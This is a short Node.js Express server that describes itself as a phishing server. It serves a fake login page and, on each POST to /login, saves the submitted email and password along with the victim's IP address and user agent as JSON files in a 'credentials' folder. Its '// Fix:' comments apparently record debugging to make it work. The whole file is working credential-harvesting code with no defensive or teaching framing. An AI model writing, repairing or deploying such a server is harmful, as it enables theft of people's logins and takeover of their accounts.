const express = require('express');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public'));

// Create a directory to store captured credentials if it doesn't exist
const credentialsDir = path.join(__dirname, 'credentials');
if (!fs.existsSync(credentialsDir)) {
    fs.mkdirSync(credentialsDir);
}

// Serve the phishing page
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Handle login submission
app.post('/login', (req, res) => {
    // Fix: destructuring safe even if req.body is undefined
    const { email = '', password = '' } = req.body || {};
    
    // Save credentials to a file
    const credentials = {
        email,
        password,
        timestamp: new Date().toISOString(),
        ip: req.ip,
        userAgent: req.get('User-Agent')
    };
    
    // Fix: use backticks correctly for template literal
    const filename = `credentials_${Date.now()}.json`;
    const filepath = path.join(credentialsDir, filename);
    
    fs.writeFile(filepath, JSON.stringify(credentials, null, 2), (err) => {
        if (err) {
            console.error('Error saving credentials:', err);
        } else {
            console.log('Credentials saved:', filepath);
        }
    });
    
    // Send success response
    res.json({ success: true });
});

// Start the server
app.listen(PORT, () => {
    // Fix: proper console.log syntax
    console.log(`Phishing server running on port ${PORT}`);
});